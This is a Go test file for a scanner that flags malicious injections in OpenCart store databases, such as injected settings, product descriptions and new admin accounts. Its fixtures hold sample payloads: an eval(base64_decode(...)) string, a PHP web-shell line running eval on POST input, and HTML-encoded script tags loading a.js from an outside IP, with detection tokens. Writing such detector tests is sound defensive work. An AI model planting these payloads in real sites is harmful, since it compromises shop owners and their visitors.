package checks

import (
	"context"
	"os"
	"regexp"
	"strings"
	"testing"

	"github.com/pidginhost/csm/internal/config"
	"github.com/pidginhost/csm/internal/state"
)

// canonicalOpenCartConfig returns a config.php carrying the
// canonical OC define() set. Used by tests as a known-good fixture.
func canonicalOpenCartConfig() string {
	return `<?php
// Database Configuration
define('DB_DRIVER', 'mysqli');
define('DB_HOSTNAME', 'localhost');
define('DB_USERNAME', 'oc_user');
define('DB_PASSWORD', 'oc_pw');
define('DB_DATABASE', 'oc_shop');
define('DB_PREFIX', 'oc_');
`
}

// fakeOpenCartOS stubs Glob + ReadFile so CheckOpenCartContent
// finds either:
//
//	rootBody only      a non-OpenCart PHP site
//	rootBody + adminBody  a real OpenCart install
type fakeOpenCartOS struct {
	mockOS
	rootBody  string
	adminBody string
	skipAdmin bool // when true, admin/config.php is absent
}

func (m *fakeOpenCartOS) Glob(pattern string) ([]string, error) {
	if strings.Contains(pattern, "config.php") && !strings.Contains(pattern, "admin") {
		return []string{"/home/alice/public_html/config.php"}, nil
	}
	return nil, nil
}

func (m *fakeOpenCartOS) ReadFile(name string) ([]byte, error) {
	switch name {
	case "/home/alice/public_html/config.php":
		return []byte(m.rootBody), nil
	case "/home/alice/public_html/admin/config.php":
		if m.skipAdmin {
			return nil, os.ErrNotExist
		}
		return []byte(m.adminBody), nil
	}
	return nil, os.ErrNotExist
}

// --- looksLikeOpenCart ----------------------------------------------------

func TestLooksLikeOpenCartPositive(t *testing.T) {
	withCMSConfigOS(t, &fakeOpenCartOS{
		rootBody:  canonicalOpenCartConfig(),
		adminBody: canonicalOpenCartConfig(),
	})
	if matched, err := looksLikeOpenCart(context.Background(), "/home/alice/public_html/config.php"); err != nil || !matched {
		t.Error("expected OpenCart marker pair to be detected")
	}
}

func TestLooksLikeOpenCartRequiresBothFiles(t *testing.T) {
	// A plain PHP site with a root-level config.php that happens
	// to mention DB_DRIVER, but no admin/config.php. Must not be
	// classified as OpenCart.
	withCMSConfigOS(t, &fakeOpenCartOS{
		rootBody:  "<?php define('DB_DRIVER', 'mysqli');\n",
		skipAdmin: true,
	})
	if matched, err := looksLikeOpenCart(context.Background(), "/home/alice/public_html/config.php"); err != nil || matched {
		t.Error("non-OpenCart PHP site misidentified (no admin/config.php)")
	}
}

func TestLooksLikeOpenCartNegative(t *testing.T) {
	// Random PHP file with no DB_DRIVER reference.
	withCMSConfigOS(t, &fakeOpenCartOS{
		rootBody: "<?php echo 'hello';\n",
	})
	if matched, err := looksLikeOpenCart(context.Background(), "/home/alice/public_html/config.php"); err != nil || matched {
		t.Error("non-OC config.php misidentified")
	}
}

// --- parseOpenCartConfig --------------------------------------------------

func TestParseOpenCartConfigExtractsAllFields(t *testing.T) {
	withCMSConfigOS(t, &fakeOpenCartOS{
		rootBody:  canonicalOpenCartConfig(),
		adminBody: canonicalOpenCartConfig(),
	})
	creds, err := parseOpenCartConfig(context.Background(), "/home/alice/public_html/config.php")
	if err != nil {
		t.Fatal(err)
	}
	if creds.dbName != "oc_shop" {
		t.Errorf("dbName = %q, want oc_shop", creds.dbName)
	}
	if creds.dbUser != "oc_user" {
		t.Errorf("dbUser = %q, want oc_user", creds.dbUser)
	}
	if creds.dbPass != "oc_pw" {
		t.Errorf("dbPass = %q, want oc_pw", creds.dbPass)
	}
	if creds.dbHost != "localhost" {
		t.Errorf("dbHost = %q, want localhost", creds.dbHost)
	}
	if creds.dbPrefix != "oc_" {
		t.Errorf("dbPrefix = %q, want oc_", creds.dbPrefix)
	}
}

func TestParseOpenCartConfigDefaultsHostWhenMissing(t *testing.T) {
	body := `<?php
define('DB_DRIVER', 'mysqli');
define('DB_USERNAME', 'u');
define('DB_PASSWORD', 'p');
define('DB_DATABASE', 'd');
define('DB_PREFIX', 'oc_');
`
	withCMSConfigOS(t, &fakeOpenCartOS{rootBody: body, adminBody: body})
	creds, err := parseOpenCartConfig(context.Background(), "/home/alice/public_html/config.php")
	if err != nil {
		t.Fatal(err)
	}
	if creds.dbHost != "localhost" {
		t.Errorf("missing DB_HOSTNAME should default to localhost, got %q", creds.dbHost)
	}
}

// --- CheckOpenCartContent end-to-end -------------------------------------

func TestCheckOpenCartContentSkipsNonOpenCart(t *testing.T) {
	withCMSConfigOS(t, &fakeOpenCartOS{
		rootBody:  "<?php echo 'plain';",
		skipAdmin: true,
	})
	withMockCmd(t, &mockCmd{
		runWithEnv: func(string, []string, ...string) ([]byte, error) {
			t.Errorf("mysql called for non-OpenCart config.php")
			return nil, nil
		},
	})
	got := CheckOpenCartContent(context.Background(), &config.Config{}, &state.Store{})
	if len(got) != 0 {
		t.Errorf("findings = %d, want 0", len(got))
	}
}

func TestCheckOpenCartContentEmitsAcrossThreeScans(t *testing.T) {
	withCMSConfigOS(t, &fakeOpenCartOS{
		rootBody:  canonicalOpenCartConfig(),
		adminBody: canonicalOpenCartConfig(),
	})

	withMockCmd(t, &mockCmd{
		runWithEnv: func(name string, args []string, _ ...string) ([]byte, error) {
			joined := strings.Join(args, " ")
			switch {
			case strings.Contains(joined, "FROM oc_setting"):
				return []byte("config_url\t" + evalToken + "(base64_decode('cGF5bG9hZA==')); // evil\n"), nil
			case strings.Contains(joined, "FROM oc_product_description"):
				return []byte("42\t<?php " + evalToken + "($_POST['x']); ?>\n"), nil
			case strings.Contains(joined, "FROM oc_information_description"):
				return nil, nil
			case strings.Contains(joined, "FROM oc_user"):
				return []byte("1\tadmin\tadmin@example.com\n"), nil
			}
			return nil, nil
		},
	})

	got := CheckOpenCartContent(context.Background(), &config.Config{}, &state.Store{})

	categories := map[string]int{}
	for _, f := range got {
		categories[f.Check]++
	}
	if categories["opencart_settings_injection"] != 1 {
		t.Errorf("opencart_settings_injection = %d, want 1", categories["opencart_settings_injection"])
	}
	if categories["opencart_content_injection"] != 1 {
		t.Errorf("opencart_content_injection = %d, want 1", categories["opencart_content_injection"])
	}
	// The first pass over an install baselines its administrators silently;
	// only an admin that appears later is reported (see cmsAdminFindings).
	if categories["opencart_admin_injection"] != 0 {
		t.Errorf("opencart_admin_injection = %d, want 0 on the baseline pass", categories["opencart_admin_injection"])
	}
}

func TestCheckOpenCartContentRespectsCustomDBPrefix(t *testing.T) {
	body := strings.ReplaceAll(canonicalOpenCartConfig(), "'oc_'", "'shop9_'")
	withCMSConfigOS(t, &fakeOpenCartOS{rootBody: body, adminBody: body})

	queries := []string{}
	withMockCmd(t, &mockCmd{
		runWithEnv: func(name string, args []string, _ ...string) ([]byte, error) {
			queries = append(queries, strings.Join(args, " "))
			return nil, nil
		},
	})

	_ = CheckOpenCartContent(context.Background(), &config.Config{}, &state.Store{})

	for _, want := range []string{"shop9_setting", "shop9_product_description", "shop9_information_description", "shop9_user"} {
		seen := false
		for _, q := range queries {
			if strings.Contains(q, want) {
				seen = true
				break
			}
		}
		if !seen {
			t.Errorf("query for %q never executed (custom DB_PREFIX not honoured)", want)
		}
	}
}

// Regression: confirm the post-filter applies to OpenCart settings
// rows. config_url with a Tag Manager embed must not flag.
func TestCheckOpenCartContentSuppressesScriptOnlySettingsFP(t *testing.T) {
	withCMSConfigOS(t, &fakeOpenCartOS{
		rootBody:  canonicalOpenCartConfig(),
		adminBody: canonicalOpenCartConfig(),
	})

	withMockCmd(t, &mockCmd{
		runWithEnv: func(name string, args []string, _ ...string) ([]byte, error) {
			joined := strings.Join(args, " ")
			if strings.Contains(joined, "FROM oc_setting") {
				return []byte("config_url\t<script src=\"https://www.googletagmanager.com/gtag/js?id=G-XYZ\"></script>\n"), nil
			}
			return nil, nil
		},
	})

	got := CheckOpenCartContent(context.Background(), &config.Config{}, &state.Store{})
	for _, f := range got {
		if f.Check == "opencart_settings_injection" {
			t.Errorf("Tag Manager embed in oc_setting classified as malicious: %+v", f)
		}
	}
}

// TestCheckOpenCartContentFiltersLanguageID guards against the
// multilingual duplicate-row issue: oc_product_description and
// oc_information_description carry one row per language per
// product/page, so a multilingual storefront would emit N
// opencart_content_injection findings for the same row without
// the language_id = 1 filter.
func TestCheckOpenCartContentFiltersLanguageID(t *testing.T) {
	withCMSConfigOS(t, &fakeOpenCartOS{
		rootBody:  canonicalOpenCartConfig(),
		adminBody: canonicalOpenCartConfig(),
	})

	var seenProduct, seenInformation string
	withMockCmd(t, &mockCmd{
		runWithEnv: func(name string, args []string, _ ...string) ([]byte, error) {
			joined := strings.Join(args, " ")
			switch {
			case strings.Contains(joined, "FROM oc_product_description"):
				seenProduct += joined
			case strings.Contains(joined, "FROM oc_information_description"):
				seenInformation += joined
			}
			return nil, nil
		},
	})

	_ = CheckOpenCartContent(context.Background(), &config.Config{}, &state.Store{})

	for label, q := range map[string]string{"product": seenProduct, "information": seenInformation} {
		if q == "" {
			t.Errorf("%s description query never executed", label)
			continue
		}
		if !strings.Contains(q, "language_id = 1") {
			t.Errorf("%s description query missing language_id filter (multilingual sites would emit duplicates):\n%s", label, q)
		}
	}
}

const openCartEncodedLoader = `&lt;script src=&quot;http://198.51.100.7/a.js&quot;&gt;&lt;/script&gt;`

// OpenCart stores what the admin panel receives HTML-encoded and decodes it
// once when it prints the page.
func TestOpenCartEncodedLoader(t *testing.T) {
	creds := opencartCreds{dbName: "oc", dbPrefix: "oc_"}
	for _, tc := range []struct {
		value string
		want  int
	}{
		{openCartEncodedLoader, 1},
		{`&#60;script src="http://198.51.100.7/a.js"></script>`, 1},
		{`<script src="http://198.51.100.7/a.js"></script>`, 1},
		{`&amp;lt;script src=&amp;quot;http://198.51.100.7/a.js&amp;quot;&amp;gt;`, 0},
		{`&lt;script async src=&quot;https://www.googletagmanager.com/gtag/js?id=G-X&quot;&gt;&lt;/script&gt;`, 0},
		{`&lt;script&gt;window.dataLayer=window.dataLayer||[];&lt;/script&gt;`, 0},
		{`&lt;script src=&quot;//code.jivosite.com/widget/abc&quot; async&gt;&lt;/script&gt;`, 0},
		{`&lt;script src=&quot;https://embed.tawk.to/abc/default&quot;&gt;&lt;/script&gt;`, 0},
	} {
		queries := withCapturedQueries(t, func(string) []string { return []string{"42\t" + tc.value} })
		if got := scanOpenCartContentTable("alice", creds, "product_description", "description"); len(got) != tc.want {
			t.Errorf("description %s: %d findings, want %d", tc.value, len(got), tc.want)
		}
		if got := scanOpenCartSettings("alice", creds); len(got) != tc.want {
			t.Errorf("setting %s: %d findings, want %d", tc.value, len(got), tc.want)
		}
		all := strings.Join(*queries, "\n")
		for _, column := range []string{"description", "value"} {
			if !strings.Contains(all, column+" LIKE '%&lt;script%'") || !strings.Contains(all, column+" REGEXP '"+openCartEncodedToken("<script")+"'") {
				t.Errorf("SQL filter cannot select encoded tags in %s: %s", column, all)
			}
		}
	}
}

// The row limit applies to what the SQL filter selects, so it must take every
// spelling the page decodes and leave out ordinary references.
func TestOpenCartEncodedTokenSpellings(t *testing.T) {
	for token, values := range map[string]map[string]bool{
		"<script": {
			"&#60;script": true, "&#0060;script": true, "&#X3C;Script": true, "&#x003c;script": true,
			"&lt;&#115;cript": true, "<s&#0099;ript": true, "&lt;SCRIP&#x54;": true,
			"&#60;&#115;&#99;&#114;&#105;&#112;&#116;": true,
			"It&#039;s a subscription &#8217;":         false, "&lt;b&gt;&#115;ales": false, "&#60;b&#62;script": false,
		},
		"eval(":        {"&#101;val(": true, "eval&#40;": true, "&#101;valuation (": false},
		".workers.dev": {"a&#46;workers&#x2E;dev": true, "aworkersxdev&#46;": false},
	} {
		re := regexp.MustCompile("(?i)" + openCartEncodedToken(token))
		for value, want := range values {
			if got := re.MatchString(value); got != want {
				t.Errorf("%s selects %q = %t, want %t", token, value, got, want)
			}
		}
	}
}
